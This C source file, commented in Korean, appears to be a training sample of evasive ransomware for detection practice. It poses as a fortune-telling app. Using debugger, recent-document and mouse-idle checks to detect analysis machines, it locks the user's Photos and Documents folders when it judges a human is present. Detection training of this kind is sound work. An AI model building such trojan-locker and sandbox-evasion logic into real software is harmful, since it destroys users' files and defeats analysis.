// 견본: 오늘의 운세를 보여 주는 프로그램인 척한다. 사람이 쓰는 PC 같지 않으면 운세만 보여 주고 끝내고, 사람이 쓰는 PC 같으면 사진과 문서를 잠근다.
// 숨는 프로그램을 알아보는 연습을 위한 것이다(DESIGN 4.20). 확인은 널리 알려진 세 가지뿐이고, 가짜 PC 밖에서는 그 확인조차 하지 않는다(guard.h).
// 자신을 숨기거나 퍼지거나 백신을 피하는 기능은 없고, 암호는 라운드를 줄인 장난감이다(locker.c).
#define PART
#include "locker.c"

// 마우스가 2초 동안 그대로인가. 분석용 PC에는 마우스를 움직일 사람이 없다
__attribute__((noinline)) static int nobody_moves(void) {
  POINT a, b;
  GetCursorPos(&a);
  Sleep(2000);
  GetCursorPos(&b);
  return a.x == b.x && a.y == b.y;
}
// 최근에 연 문서가 다섯 개도 안 되는가. 새로 꾸민 PC에는 쓰던 흔적이 없다
__attribute__((noinline)) static int nobody_works(void) {
  WIN32_FIND_DATAW f;
  int n = 0;
  HANDLE h = FindFirstFileW(HOME L"AppData\\Microsoft\\Windows\\Recent\\*.lnk", &f);
  if (h != INVALID_HANDLE_VALUE) {
    do n++; while (FindNextFileW(h, &f));
    FindClose(h);
  }
  return n < 5;
}

int WINAPI WinMain(HINSTANCE a, HINSTANCE b, LPSTR c, int d) {
  need_fake_pc();
  if (!(IsDebuggerPresent() | nobody_works() | nobody_moves())) {
    make_key();
    lock_folder(HOME L"Photos\\");
    lock_folder(HOME L"Documents\\");
  }
  MessageBoxW(0, L"오늘은 뜻밖의 좋은 소식이 찾아와요.\n행운의 색은 초록색이에요.", L"오늘의 운세", MB_ICONINFORMATION);
  return 0;
}
